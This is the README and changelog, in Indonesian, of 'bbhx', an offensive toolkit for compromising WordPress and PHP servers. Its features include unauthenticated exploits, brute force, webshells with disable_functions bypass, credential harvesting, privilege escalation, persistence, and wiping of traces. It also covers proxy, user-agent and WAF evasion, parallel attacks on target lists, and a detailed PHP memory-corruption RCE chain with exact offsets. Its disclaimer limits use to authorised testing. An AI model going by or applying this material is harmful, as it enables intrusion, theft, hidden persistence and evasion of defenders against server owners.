# bbhx — WordPress Exploit Toolkit + php2shell

**Versi:** `3.11.0`
**Bahasa:** PHP 8.1+ (CLI, multi-file: `bbhx.php` + `lib/*.php`)
**Dites di:** Windows + PHP 8.2.12, WordPress 7.0.1 (wp2shell, MySQL/MariaDB) & WordPress 7.2 (lab plugin, SQLite); Linux WSL Ubuntu 24.04 + PHP 8.3.6, WordPress 7.2 SQLite (locateandfilter, ics-calendar, tema NasaTheme mock, HFE 2.9.6, stack fingerprint); Docker `php:8.4.26-apache` (php2shell: RCE terkonfirmasi via chain penuh — prefork 150 + single worker, 8/8 container fresh)
**Metode:** recon → cari vuln → unauth / brute / login → **dapetin webshell PHP** → eksekusi command / panel web

`bbhx` itu tool CLI buat ngetes keamanan WordPress: recon → cari vuln → dapetin akses (lewat plugin rentan tanpa kredensial, brute force, atau kredensial valid) → pasang webshell PHP (`?bbhx=<command>`; sejak **v3.1.0** shell-nya = **bbhx shell v4**: exec engine + bypass `disable_functions` (pcntl_exec/FFI/COM/LD_PRELOAD) + file manager + DB/dump + PHP eval + aksi WP lengkap (`wpadmin`/`wpplugins`/`wpplugin`/`wpthemes`/`wpposts`/`wppost`/`wpusers`/`wpuserdel`/`wpconfig`/`wpcli`) + panel web ber-kunci `?bbhx=panel&k=<key>` dengan tab WordPress, plus action `upgrade` buat naikin shell lama ke v4) → eksekusi command di server. Sejak **v2.5.0** kodenya di-split: `bbhx.php` cuma entry point (args + dispatch), logic-nya pecah jadi module-module di folder `lib/` biar gak pusing baca satu file raksasa.

Sejak **v3.10.0** bbhx punya dua **lane**: `wp` (WordPress: recon → vuln → shell → admin → cmd) dan `php2shell` (PHP core unauth RCE CVE-2026-109618 / CVE-2026-109619). Jalanin `php bbhx.php` tanpa argumen → menu interaktif buat pilih lane; atau langsung `php bbhx.php wp -u URL ...` / `php bbhx.php php2shell -u URL ...`. Perintah lama (`php bbhx.php -u URL php2shell ...` / `-u URL scan`) tetap jalan.

Sejak **v3.11.0** request HTTP bisa lewat **proxy** (`--proxy`, HTTP/HTTPS/SOCKS) dan **stealth** (`--stealth` / `--delay` / `--jitter` / `--rate` / `--rotate-ua`: jeda acak, batas rate, rotasi User-Agent + header browser), dan semua action dengan `--json` ngeluarin **satu dokumen JSON seragam** (`{tool, ok, action, lane, target, error, elapsed_ms, http, ...data}`) — termasuk yang gagal di tengah jalan / exit awal.

> ⚠️ **Hybrid Python opener (branch `hybrid`)**: lapisan pembuka (banner, menu interaktif pilih lane, launcher) bisa jalan pakai Python 3 stdlib-only lewat `python bbhx.py` — tanpa argumen / cuma token lane (`wp` / `php2shell`) → menu di Python, lalu perintah diteruskan ke engine PHP (`bbhx.php` + `lib/*.php`) dengan `BBHX_NO_BANNER=1` biar banner gak dobel. Menu Python nanya juga **opsi lanjutan HTTP** opsional (`--proxy`, `--stealth`, `--timeout`, `--ua`; Enter = default) sebelum lanjut ke engine. `python bbhx.py doctor` ngecek kesehatan Python + engine PHP (versi PHP >= 8.1, ekstensi `curl`/`openssl`/`zip`/`simplexml`, 64-bit; `doctor --json` opsional). **`python bbhx.py swarm -f targets.txt`** = runner multi-target paralel (worker pool → engine PHP `--json` per target, `--workers`, `--retries`, `--jsonl`, `--resume`, proxy pool `--proxies` rotasi per target/attempt, auto-lane `stack` → WordPress pakai `wp`, PHP kena php2shell + Apache pakai `php2shell`, ringkasan shell/admin/vuln + rekap proxy). **`python bbhx.py tty -u URL [--shell URL]`** = terminal interaktif Python lewat HTTP shell (cwd persisten, history, upload/download, auto-reconnect). Post-exploit shell v4 + CLI: `harvest`, `privesc`, `pivot`, `persist` (mu-plugin + drop-in + `.user.ini` + cron), `cleanup`/`wipe --force` (hapus jejak + shell). Perintah CLI langsung (`python bbhx.py wp -u URL scan`, `--help`, `--json`, dll.) diteruskan apa adanya ke PHP. **`auto` aman default + opt-in galak**: default cuma scan → plan → inject → info → cmd; `--auto-full` ngumpulin kandidat shell (maks 6) → pilih terbaik → upgrade v4 → harvest → wpadmin → persist (default mu) → dump (kalau `--out`/`--tables`) → cmd; `--auto-cleanup` / `--auto-wipe` bersih-bersih jejak di akhir (butuh `--force` internal, opt-in); `--no-fallback` matiin fallback cross-lane (`wp` gagal total → `php2shell`, `php2shell` gagal + target WordPress → `auto` wp; wp→php2shell cuma jalan kalau ada `--probe` atau `--cmd` + `--fetch`, selain itu skip). Engine action/exploit/payload/selftest tetap 100% PHP; `python bbhx.py selftest` = 79 cek yang sama. Di engine PHP, `Http` sekarang punya **proxy pool + WAF adaptive**: `--proxies FILE` / `--proxy @FILE` rotasi round-robin antar proxy, cooldown proxy yang kena WAF/konek gagal (`--proxy-cooldown`), deteksi Cloudflare/Imunify/Wordfence/429 + retry backoff eksponensial + rotasi proxy/UA (`--waf-retries`, `--waf-backoff`), statistik di `http.waf` (JSON). **`python bbhx.py report hasil.jsonl -o report.html`** = laporan HTML mandiri (CSS inline) dari JSONL swarm / JSON engine: ringkasan, tabel shell/admin/vuln, hasil per target (lane/action, badge OK/GAGAL, tahap auto, elapsed, proxy, error), rekap proxy, lampiran JSON mentah (nilai rahasia dimask default; `--no-redact`/`--no-raw`/`--json`/`--title`), semua nilai di-escape (aman XSS). Butuh `php` di PATH (atau set `BBHX_PHP=/path/ke/php`). Regression harness lintas-OS (stdlib-only, dummy site + logging proxy Python + dummy WAF Cloudflare + dummy shell tty + `php -S` payload): `python tools/hybrid_regression.py` (49 cek).
>
> ⚠️ **Disclaimer legal**
> Tool ini cuma buat **edukasi** dan **pengujian ke sistem yang lo punya sendiri atau yang lo punya izin tertulis buat dites** (lab lokal, CTF, bug bounty dengan scope jelas, atau engagement pentest resmi).
> Nyoba akses, upload shell, atau jalanin command ke server orang lain tanpa izin itu **ilegal** (di Indonesia: UU ITE). Risiko sepenuhnya tanggung jawab lo.

---

## Kenapa bbhx?

Tool ini di rilis awal sempat pakai nama `php2shell`. Karena nama itu udah dipakai tool/proyek lain, mulai **v2.0.0** semuanya di-rename jadi **bbhx** (ngikutin nama repo `bbh-xproject`): file utama `bbhx.php`, parameter shell `?bbhx=`, shell default `bbhx.php`, prefix file temp `bbhx_*`.

Yang diambil dari pendekatan `php2shell` cuma **metodenya** — pola umum recon WordPress → cocokkan vuln → coba akses (unauth / brute / login) → upload webshell → eksekusi command. Implementasi, nama, dan kode di repo ini milik bbhx sendiri; kita gak pakai nama, kode, atau ngaku-ngaku sebagai karya pembuat tool lain.

---

## Versi

### v3.11.0 (rilis terakhir) — proxy + stealth (jitter/UA rotasi/rate) + JSON seragam semua action

- **Proxy** (`--proxy URL`): semua request yang lewat class `Http` dikirim via `CURLOPT_PROXY` + `CURLOPT_PROXYTYPE` (dukung `http://`, `https://`, `socks4://`, `socks4a://`, `socks5://`, `socks5h://`; `host:port` tanpa skema otomatis dianggep `http://`). Kredensial `user:pass@host:port` dipasang ke `CURLOPT_PROXYUSERPWD` dan **dimask** (`user:***@host`) di output/JSON. `CURLOPT_NOPROXY` di-set kosong supaya env `NO_PROXY` lokal (mis. `127.0.0.1`) gak diam-diam mem-bypass proxy yang diminta eksplisit. Proxy invalid ditolak sebelum request (exit 1). Catatan jujur: proxy berlaku buat modul yang lewat `Http` (lane `wp`, `stack`, deteksi WP awal di lane `php2shell`); chain php2shell (OOM/leak/RCE) pakai socket mentah langsung ke target — kalau `--proxy` dipakai di `php2shell`, bbhx kasih warning.
- **Stealth**:
  - `--stealth` = preset `--delay 60 --jitter 300 --rotate-ua` + header browser (`Accept`, `Accept-Language: en-US,en;q=0.9`, `Upgrade-Insecure-Requests`).
  - `--delay MS` (jeda tetap antar request), `--jitter MS` (tambahan acak `0..MS` ms), `--rate N` (maksimal N request/detik → min interval `1000/N` ms). Dihitung di `Http::throttle()` sebelum tiap `curl_exec()`.
  - `--rotate-ua`: User-Agent acak dari pool 7 UA realistis (Chrome/Edge/Firefox/Safari di Windows/macOS/Linux) tiap request; `--ua` eksplisit menang atas rotasi. Header stealth digabung tanpa menimpa header yang sudah di-set pemanggil (`Http::apply_curl()`); probe timing `mod-pe` juga ikut proxy/UA pool.
  - Kalau aktif, mode teks nampilin baris `» NET proxy http://... · delay 60ms · jitter 300ms · rotate-ua · browser-headers`; JSON punya blok `http`.
- **JSON seragam** (`--json`): output = satu dokumen dengan field wajib `tool`, `ok`, `action`, `lane`, `target`, `error`, `elapsed_ms`, `http` (`proxy`/`delay_ms`/`jitter_ms`/`rate`/`rotate_ua`/`headers`), lalu key data action apa adanya (`home_code`, `plugins`, `php2shell`, `selftest`, ...). Diemit lewat `register_shutdown_function` → **exit awal mana pun tetap ngeluarin JSON** (validasi `--cmd` kosong, `panel`/`info` tanpa shell, lane error, proxy invalid, URL wajib, `Throwable` fatal). `ok` diinfer dari key sukses action (`panel`, `shell_info`, `php2shell.ok`, `auto` shell/ics, `brute_hits` non-kosong, `selftest.ok`, dll.); `scan`/`vuln`/`enum`/`stack` dengan `home_code 0` (target gak bisa dihubungi) = `ok=false` + `error` berisi pesan curl. Kontrak exit: `--json` dengan `ok=false` → exit 1. Log debug tetap ke stderr; stdout cuma JSON.
- **Selftest** 70 cek hijau (+2: `stealth/proxy` — parsing opsi, preset/override, validasi + mask proxy http/socks5, rumus jeda delay+jitter+rate, isi properti `Http`; `json seragam` — field wajib di semua dokumen, infer `ok`/`error` untuk sukses/gagal/exit awal/`home_code 0`, blok `http`).
- **Tes nyata** (Windows PHP 8.2.12, target dummy `127.0.0.1:18099` + proxy logging `127.0.0.1:18098`): `stack --proxy` → 7/7 request tercatat lewat proxy (UA default); `stack --stealth --proxy` → 7/7 request bawa `Accept-Language: en-US,en;q=0.9`, 5–6 UA berbeda, elapsed ~1.4–1.8 dtk; `--rotate-ua --delay 100` tanpa proxy → elapsed ~0.8 dtk buat 7 request; proxy mati → JSON `ok=false`, `error: "target tidak bisa dihubungi: Failed to connect to 127.0.0.1 port 18097 ..."`, exit 1; `cmd` tanpa `--cmd` / tanpa URL / lane error / proxy invalid → JSON valid + exit 1; `selftest --json` → JSON valid `ok=true` total 70 failed 0.

### v3.10.0 — UI lane: menu interaktif pilih `wp` / `php2shell` + CLI lane

- **Dua lane resmi**: `wp` (WordPress Exploit Toolkit: scan, vuln, enum, stack, brute, shell, cmd, panel, ..., auto/exploit) dan `php2shell` (PHP core unauth RCE CVE-2026-109618 / CVE-2026-109619 — gate stack + chain A1/B1/A2/B2 + proof). Brand tetap **bbhx**; tagline banner jadi `W O R D P R E S S  /  P H P 2 S H E L L  T O O L K I T` dan baris startup nampilin `» LANE <wp|PHP2SHELL>  » TARGET <url>  » ACTION <action>`.
- **Menu interaktif** (`lib/menu.php`, `bbhx_interactive()`): `php bbhx.php` tanpa argumen (atau cuma `--no-color`/`--debug`, atau cuma token lane `php bbhx.php wp` / `php bbhx.php php2shell`) → banner + kotak `PILIH LANE`:
  - `[1] WP` → prompt URL → menu action WP (`scan`, `vuln`, `enum`, `stack`, `brute`, `shell`, `auto`, atau ketik nama action lain seperti `cmd`/`panel`/`sql`); `cmd` nanya command + cwd, `brute`/`shell` nanya user/pass (opsional), `auto`/`exploit` nanya `--auto-cmd`/`--only`/`--skip`.
  - `[2] PHP2SHELL` → prompt URL → menu mode: `[1] probe` (gate + OOM + OOB leak), `[2] exploit` (chain penuh + proof file), `[3] blind` (chain penuh tanpa proof); nanya profil (opsional), workers (default profil 150; 1 = tanpa pin), retries (3), lalu command remote (`id`), path file proof (`/var/www/html/p1`), dan URL fetch (default `/p1` → `--fetch`).
  - Input `0` di prompt pilih lane / URL / action-mode = balik atau batal; EOF stdin = batal dengan pesan jelas (exit 1). Prompt baca `STDIN`, jadi bisa dites lewat pipe.
- **CLI lane** (tetap kompatibel lama):
  - `php bbhx.php wp -u URL [action] [options]` — lane WordPress.
  - `php bbhx.php php2shell -u URL [options]` — lane PHP2SHELL (action default `php2shell`; bentuk lama `-u URL php2shell ...` tetap jalan).
  - Campur lane (`wp ... php2shell`) atau action WP di lane php2shell (`php2shell -u URL scan`) ditolak dengan pesan + contoh yang benar (exit 1).
  - `--help` / `wp --help` / `php2shell --help` sekarang 3 layar terpisah (umum, lane WP, lane PHP2SHELL).
- **Selftest** 68 cek hijau (+2: `lane wp/php2shell` — token lane, default action, kompatibilitas lama, kombinasi campur ditolak; `menu helper` — `bbhx_menu_proof_cmd()` `id`+path → `id>path` tanpa nimpa redirect lama, fetch default `/p1`, peta action WP tanpa php2shell/selftest, lane info, tagline banner).
- **Tes lab**: menu interaktif `php bbhx.php` → `[2] PHP2SHELL` → URL lab `http://127.0.0.1:18110` → `[2] exploit` → `id`, `/var/www/html/p1`, `/p1` → **RCE terkonfirmasi** (proof `uid=33(www-data) gid=33(www-data) groups=33(www-data)`, exit 0); CLI lane `php bbhx.php php2shell -u http://127.0.0.1:18110 --probe` (gate + leak ok, exit 0) dan `--cmd "id>/var/www/html/p_lanecli" --fetch /p_lanecli` (RCE terkonfirmasi, exit 0); CLI lane `php bbhx.php wp -u http://127.0.0.1:9 stack` (routing lane WP OK). Tidak ada perubahan pada chain/profil php2shell.

### v3.9.1 — fix php2shell: parser leak nerima pointer 0x60..–0x7f.. (mmap_rnd_bits=32) → RCE kebukti di lab

- **Akar masalah "leak gagal / 0 pointer"**: `p2s_parse_leak()` cuma scan qword di rentang `0x7f0000000000..0x800000000000` (asumsi kernel standar `mmap_rnd_bits=28`). Di kernel WSL2 `mmap_rnd_bits=32`, heap/libphp di-`mmap` di `0x72..–0x79..` — window leak sebenarnya berisi **6646–8756 pointer** (top qword `zval_ptr_dtor` 1095×, bucket 7495 / 1095 / 87 / 79, persis referensi) tapi semuanya terbuang filter → dilaporkan "tidak ada pointer heap". Referensi `exploit.py` yang belum ditambal gagal di kernel ini karena sebab yang sama.
- **Fix**: `ptr_min` profil `php-8.4.26-mod-php-trixie-amd64` → `0x600000000000` (`ptr_max` tetap `0x800000000000`; x86_64 kanonik user-space). Selftest `p2s_parse_leak` nambah kasus sintetis pointer 0x79.. (`libphp 0x79968eb6d000` → main `0x79968ce00000`). Total tetap **66 cek hijau**.
- **Hasil lab WSL2 Docker `php:8.4.26-apache` stock** (port 18110, `php.ini-production`, 128M, `display_errors=Off`):
  - single-worker (`--workers 1`): `php2shell --cmd "id>/var/www/html/p1" --fetch /p1` → **RCE terkonfirmasi**, proof `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
  - official prefork 150 (`--workers 150`, pin 149/149): **RCE terkonfirmasi** — run 1 container fresh 1/1; run kedua di container+worker sama 1/1 (`main`/`libphp` sama, cmd `id; uname -a` proof OK); `--probe` 1/1; `--json` 1/1 (`php2shell.ok=true`, `stage=proof`); loop **8/8 container fresh sukses di percobaan pertama**.
  - Windows PHP 8.2.12 CLI → WSL Docker: full chain 1/1 sukses.
  - Detail run 8/8: `decoded=819208 B`, 6646 pointer unik, `zval_ptr_dtor` 1095×, `libphp` ASLR bervariasi `0x72d9…`–`0x7f7c…`, delta libphp–main valid `0x1A..–0x1F..`, proof `www-data`.
- **Catatan**: perbaikan ini juga menegaskan komponen lain modul (A1, B1, parser bucket, A2, B2 fake HashTable, proof fetch) benar — tidak ada perubahan bentuk request. Kernel `mmap_rnd_bits=28` (0x7f..) tetap tercakup rentang baru.

### v3.9.0 — modul php2shell (CVE-2026-109618 / CVE-2026-109619, unauth RCE PHP core)

- **Modul baru `lib/mod-php2shell.php`** (prefix `p2s_*`, action CLI `php2shell`, `cmd_php2shell()`): implementasi chain **pure 9bie** untuk lane core/PHP/server (tanpa plugin). Gate pakai DB stack (`stack_hits()` / `stack_ver_vuln()`): PHP 8.4.26 / 8.3.35 / ≤ 8.1 (EOL) kena; fixed 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12; 8.6+ aman.
- **Profil exact-build yang didukung cuma satu**: `php-8.4.26-mod-php-trixie-amd64` (`chain=production_modphp`, image stock `php:8.4.26-apache`, Debian trixie, amd64; sha256 `libphp.so` `51663cf883b1…`; `display_errors=Off`, `memory_limit=128M`, `post_max_size=8M`, `session.upload_progress.enabled=On`, prefork 150 worker). Offset: `zif_system` `0x465370`, `zval_ptr_dtor` `0x65eb60`, `htdata` `0xF8398`; delta libphp-main `0x1A00000..0x1F00000`; bucket main diharap 87 pointer.
- **Alur chain** (mirror byte-level dari referensi `exploit.py` + `pure/`):
  1. `p2s_pin_workers()`: tahan `workers-1` koneksi POST parsial (`Content-Length: 1048576` tanpa body) supaya cuma 1 child Apache yang melayani chain; `--workers 1` = tanpa pin.
  2. `p2s_warm()` → `p2s_send_a1()`: multipart **chunked** (~body raksasa, bypass `post_max_size`) berisi `PHP_SESSION_UPLOAD_PROGRESS` + 860 field file nested depth-64 + filler → OOM di END-cleanup `send_cookie`, session upload progress nyangkut. Target menjawab HTTP 500 (headers-only).
  3. `p2s_send_b1()`: POST chunked ~33 MB (`LEAK_SPEC` 14×G:511 + G:400 + G:511 + X:900) → OOB read window heap → `Set-Cookie: PHPSESSID=<urlencoded>`; `p2s_parse_leak()` decode cookie, scan qword 8-byte di rentang `0x600000000000..0x800000000000` (ASLR mmap base bisa turun sampai ~0x70.. di kernel `mmap_rnd_bits=32` seperti WSL2 — bukan cuma 0x7f..), ambil qword paling umum = `zval_ptr_dtor`, hitung `libphp = zdtor - dtor`, bucket 2 MiB, buang bucket libphp + bucket id dominan, urutkan kandidat berdasarkan `|count - 87|` lalu count, saring delta `libphp - main` ∈ `0x1A00000..0x1F00000` (maks 3 kandidat).
  4. `p2s_send_a2()` (plain POST, 880 nested + 115 filler) → `p2s_send_b2()` (500 spray `s%09d` + `p2s_build_ht()` 384 B: fake HashTable + fake `execute_data` + fake `zend_string` berisi command, `pDestructor = zif_system`) → `p2s_fetch_proof()` polling `--fetch URL` (baseline sebelum chain, harus code 200, body non-kosong, beda dari baseline).
- **Opsi**: `--profile NAMA` (default auto dari versi PHP + Apache), `--workers N` (default 150; 1 = tanpa pin), `--retries N` (default 3), `--probe` (berhenti setelah leak, tanpa A2/B2), `--cmd CMD` (default `id`; maks **200 byte**, tanpa NUL), `--fetch URL` (bukti eksekusi; relatif/absolut), `--zif-offset/--dtor-offset/--htdata-offset HEX` (override kalibrasi manual, ditandai di output), `--force` (jalankan walau gate bilang safe). Tanpa `--fetch`: status `ok=false` + warning **blind** (gak pernah klaim sukses tanpa bukti). Command max 200 byte, butuh PHP CLI 64-bit (`PHP_INT_SIZE >= 8`).
- **Katalog `p2s_catalog()`** (info, belum didukung): 9 build godylockz — `production` cuma 8.4.26 mod_php trixie; `legacy` (8.3.35, 8.4.25, 8.4.26 bookworm, 8.5.11, php-lab) belum di-port; `8.3.33` leak-only; `fpm` (7.4.33, 8.4.26-fpm) butuh `session.upload_progress.cleanup=Off` dan belum didukung. Profil yang gak cocok ditolak dengan daftar katalog (`p2s_catalog_for_version()`).
- **Batasan**: cuma Apache **mod_php prefork** amd64 + build exact (offset beda = salah alamat → biasanya crash worker, bukan RCE); FPM / threaded MPM / cli-server / aarch64 / legacy belum didukung. Langkah leak **deterministik** selama bentuk request sama dengan referensi (bukti lab di bawah); kalau leak/delta/proof gak lolos, modul retry penuh dan jujur lapor gagal (`ok=false`, exit 1) setelah `--retries`.
- **Selftest** (waktu rilis v3.9.0: 66 cek hijau; sekarang 70 — +2 cek lane/menu di v3.10.0, +2 cek stealth/proxy & JSON seragam di v3.11.0) (+9: `vuln: php2shell` gate DB versi; `p2s_gate`; `p2s_pick_profile` auto 8.4.26+apache → production, nginx/8.4.27 ditolak; `p2s catalog`; `p2s_target`; `p2s_build_ht` + `p2s_spray` layout offset; `p2s_forge_fill`; `p2s A2/B2 builders` 997/998 part + nest_name cocok; `p2s_parse_leak` sintetis 50×dtor + 100 id + 87 main + decoy → main tunggal, cookie invalid/zero ditolak, plus kasus pointer 0x79.. ala WSL2 `mmap_rnd_bits=32`).
- **Tes lab Linux** (WSL2 Docker `php:8.4.26-apache` stock, port 18110, `display_errors=Off`, 128M, prefork 150; kernel WSL2 `mmap_rnd_bits=32` → pointer heap/libphp jatuh di 0x72..–0x7f..):
  - single-worker (`--workers 1`): `--cmd "id>/var/www/html/p1" --fetch /p1` → **RCE terkonfirmasi**, proof `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
  - official prefork 150 (`--workers 150`, pin 149 holder): **full chain sukses** — fresh container run pertama 1/1, run kedua di container+worker yang sama 1/1 (alamat `main`/`libphp` sama), `--probe` 1/1 (leak ok, tanpa A2/B2), `--json` 1/1; loop **8/8 container fresh** sukses di percobaan pertama (`decoded=819208 B`, `zval_ptr_dtor` 1095×, bucket 7495 / 1095 / 87 / 79, delta valid; alamat ASLR bervariasi 0x72d…–0x7f7c…).
  - Windows PHP 8.2.12 CLI → WSL Docker: **full chain sukses 1/1** (pin 149/149, RCE proof `www-data`).
  - Catatan: leak yang dulu kelihatan "probabilistik" (0 pointer di window) ternyata cuma bug filter range pointer `0x7f..` yang membuang pointer 0x79.. di kernel WSL2; window-nya sendiri selalu berisi 6646–8756 pointer (top qword `zval_ptr_dtor` 1095×, bucket main 87). Referensi `exploit.py` yang belum ditambal gagal di kernel ini karena filter yang sama.

### v3.8.0 — lane baru: fingerprint + DB CVE WordPress core / PHP / web server (tanpa plugin)

- **Modul baru `lib/mod-stack.php`** (prefix `stack_*`, **read-only / informasional, bukan jalur shell**; action CLI `stack`, juga dipanggil `scan` & `vuln`):
  - `stack_parse_server($server, $headers)`: deteksi produk + versi dari `Server` header — Apache, nginx, OpenResty, LiteSpeed, Microsoft-IIS, Caddy, PHP built-in (`PHP x.y.z Development Server`); versi PHP dari `X-Powered-By` / `Server` (`PHP/x.y.z`), hint LiteSpeed dari header `X-LiteSpeed-*`, CDN dari `cf-ray`/`x-sucuri-id`, proxy dari `Via`.
  - `stack_wp_version_guess($html)`: fallback versi WP core dari asset core `?ver=` (block-library css / wp-emoji / load-styles / load-scripts) kalau meta generator, RSS feed, dan readme.html ketutup.
  - `stack_php_probe($h)` + `stack_parse_phpinfo()`: kalau versi PHP gak ada di header, probe ringan GET `/phpinfo.php` & `/info.php` (cuma dipakai kalau ketemu halaman phpinfo).
  - `stack_fp($h, $wp, $home)`: gabungin semuanya (fallback header `wp-login.php` kalau PHP/server belum ketemu); `stack_ver_vuln($ver, $entri)` = matcher aturan cabang (`branches[branch]` = fixed pertama di cabang, `max_vuln`, `min`, `eol_below`, `unknown_at`); `stack_hits($fp)` cocokin ke `vuln_db()['stack']`; `print_stack()` nampilin fingerprint + hit (tag `[x]` = versi kena, `[?]` = versi gak ketahuan / butuh BUILD).
- **`vuln_db()['stack']`** (baru di `lib/recon.php`, 3 komponen):
  - **core** (fixed per cabang): `CVE-2026-87902` — unauth path traversal `get_page_template()` → include `.php` lokal = conditional RCE (fixed 7.1.2 / 7.0.6 / 6.9.9 / ... / 4.7.37; 7.2 aman); `CVE-2026-119977` — unauth upgrade-window RCE staging path predictable saat full-package upgrade (fixed 7.1.4 / 7.0.8 / 6.9.11 / ... / 4.7.39; CISA KEV; 7.2 aman); `wp-core-baseline-7.1.5` — rilis keamanan 7.1.5 (18 Nov 2026, 20 fix) + backport cabang (7.0.9, 6.9.12, 6.8.13, dst; 7.2 sudah termasuk).
  - **php** (fixed per cabang + `eol_below` 8.2): `CVE-2026-109618` + `CVE-2026-109619` (php2shell, unauth RCE semua SAPI, fixed 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12; 8.6+ aman); `CVE-2026-151113` dkk — batch PHP 17 Des 2026 (15 CVE: 151113 & 150630 mod_php UAF/memory corruption, 151070 SQLi gb18030 mysqlnd, 128988 command injection legacy charset, 150691 OPcache JIT, + 10 lain; fixed 8.2.37 / 8.3.38 / 8.4.29 / 8.5.14 / 8.6.1). EOL 8.1 ke bawah ditandai `eol` (backport cuma di distro, versi string bisa sama).
  - **server**: nginx — `CVE-2026-123007` (HTTP/2 flow control → unauth RCE), `CVE-2026-123633` (HTTP/2 UAF proxy), `CVE-2026-121810` (HTTP/3 UAF), `CVE-2026-123634` (resolver UAF), batch Nov 2026 lain (fixed 1.30.7 stable / 1.31.9 mainline); Apache — `CVE-2026-137827` (mod_http2 RCE via host name lookups, fixed 2.4.72), `CVE-2026-119618` (mod_http2 heap corruption/RCE, fixed 2.4.71), batch 2.4.72; LiteSpeed — `CVE-2026-93903` (< 6.3.7 build 1, low-priv tenant code exec) + LSQUIC HTTP/3 UAF (tanpa CVE; fixed 6.3.7 build 8 / 6.4.0 RC2 build 6 / OpenLiteSpeed 1.9.4; versi 6.3.7 butuh cek BUILD).
  - Catatan: versi server yang disembunyikan (`Server: nginx` / `LiteSpeed` tanpa nomor) atau PHP tanpa `X-Powered-By` tetap dilaporin sebagai hit `[?]` berisi daftar kandidat CVE buat dicek manual.
- **CLI**: action baru `stack` (entry `bbhx.php` + `cmd_stack()`), blok `STACK (WP core / PHP / web server)` ikut muncul di `scan` & `vuln`; JSON `--json` dapat key `stack` + `stack_hits`.
- **Selftest** 57 cek hijau (+3: `stack parse OK` — parser Apache/nginx/LiteSpeed/PHP built-in/cloudflare + PHP header + WP `?ver=` fallback + phpinfo; `stack core+PHP DB OK` — WP 7.1.1 kena 87902/119977/baseline, 7.1.4 baseline doang, 7.2 aman; PHP 8.3.36 aman php2shell, batch Des kena di 8.3.37/8.6.0, aman di 8.3.38/8.6.1, EOL 8.1 flag; `stack server DB OK` — nginx 1.31.8/1.30.6 vs 1.31.9/1.30.7, Apache 2.4.70 vs 2.4.72, LiteSpeed hidden/6.3.6/6.3.7/6.3.8).
- **Tes lab Linux** (WSL `/opt/hfe-lab`, WP 7.2 + PHP 8.3.6 built-in server `php -S`): action `stack` → `WordPress core 7.2 (meta generator)`, `PHP 8.3.6 (x-powered-by)`, hit `PHP 8.3.6 [CVE-2026-109618, CVE-2026-109619] php2shell` + `[CVE-2026-151113 ...] batch Des 2026`; web server `[?]` tidak terdeteksi karena `php -S` gak ngirim `Server` header (cuma `X-Powered-By`) — diuji di unit test pakai header Apache/nginx/LiteSpeed.
- **Belum ada modul exploit** core (87902/119977), nginx HTTP/2 (123007/123633) — lane ini awalnya murni fingerprint + DB; modul exploit pertama lane core/PHP = php2shell (v3.9.0).

### v3.7.0 — advisory 8 plugin (Des 2026) + probe read-only HFE (WPSEC-2026-6703)

- **`vuln_db()` nambah 8 plugin** (advisory Des 2026, verifikasi dari WPSec + wp.org changelog):
  - `elementor` ≤ 4.4.4 — Contributor+ stored XSS via link custom attributes + REST `_elementor_data` (fixed 4.4.5; `CVE-2026-162850`, `WPSEC-2026-6891`, `WPSEC-2026-6892`).
  - `header-footer-elementor` (HFE / Ultimate Addons) ≤ 2.9.9 — **unauth arbitrary shortcode execution via search query** (Search + Breadcrumbs widget, cache elemen; fixed 2.9.10; `WPSEC-2026-6703`, CVSS 5.6).
  - `hostinger-reach` ≤ 1.8.9 — unauth contact list/tag manipulation via REST contact/optinmonster (fixed 1.8.8) + Author+ IDOR form sync (fixed 1.8.10).
  - `litespeed-cache` ≤ 7.9.5 — unauth cache exposure (multisite activate page / WooCommerce guest details / comment blocks; fixed 7.9.6) + Admin+ multisite settings update (fixed 7.9.5).
  - `modern-cart` ≤ 1.1.3 — Shop Manager+ stored XSS via product name di title attribute cart recommendation (fixed 1.1.4; `WPSEC-2026-5074`).
  - `woocommerce` ≤ 11.4.1 — unauth cached store pages info exposure + Shop Manager+/Editor+ stored XSS, priv escalation & arbitrary function call (fixed 11.4.2; `WPSEC-2026-6893`..`6897`).
  - `woocommerce-payments` 10.7.x ≤ 10.7.2 — stored XSS via `$_POST['intent_id']` di order note (fixed 10.7.3; branch lain 10.8.2/10.9.2/11.3.2 dst; cek patch per-branch).
  - `wp-live-chat-support` ≤ 10.0.17 — stored XSS via REST `autoconfigure` `callus_url` (butuh nonce) + `check_update` tanpa nonce/cap (fixed 10.0.18/10.0.19).
  - `probe_plugin_slugs()` + `probe_plugin_statics()` ikut nambah 5 slug baru (sinkron 23 plugin); `auto_vector_map()` nambah 8 vektor kind `info` (bukan shell).
- **Modul baru `lib/mod-hfe.php`** (prefix `hfe_*`, **read-only, bukan jalur shell**; action CLI `hfe`, juga dipanggil `scan`/`vuln`):
  - `hfe_ver_vuln()`: rentan kalau `1.5.0 ≤ v < 2.9.10` (null kalau versi gak diketahui).
  - `hfe_markers()`: detek `hfe-search-form__input` / `hfe-search-button-wrapper`, `hfe-breadcrumbs`, `ehf-header|ehf-footer|ehf-template-`.
  - `hfe_probe()`: GET `/?s=[hfe_current_year]` (URL-encoded) → `hfe_reflect_check()` cari (a) bracket mentah `[hfe_current_year]` di value input Search / teks breadcrumb (`raw_reflect`), (b) tahun sekarang sudah menggantikan shortcode (`executed`), plus potongan `evidence`. `print_hfe()` nampilin versi, marker, dan status indikasi/eksekusi.
  - **Selftest** 54 cek hijau (+2: `vuln plugin 2026-12` — 8 plugin kena di versi target, versi patched aman, HFE 2.9.6 kena / 2.9.10 aman; `hfe probe helper` — marker, raw_reflect vs executed vs neutralized `&#x5B;..&#x5D;`, evidence).
  - **Tes lab Linux** (WSL, `/opt/hfe-lab`: WP 7.2 SQLite, Elementor 4.4.4 + HFE 2.9.6 aktif, header template pakai Search + Breadcrumbs widget): `hfe` → `header-footer-elementor 2.9.6 -> RENTAN WPSEC-2026-6703`, marker search/breadcrumbs/ehf-header, warning bracket mentah + evidence `<input ... class="hfe-search-form__input" ... value="[hfe_current_year]">`.
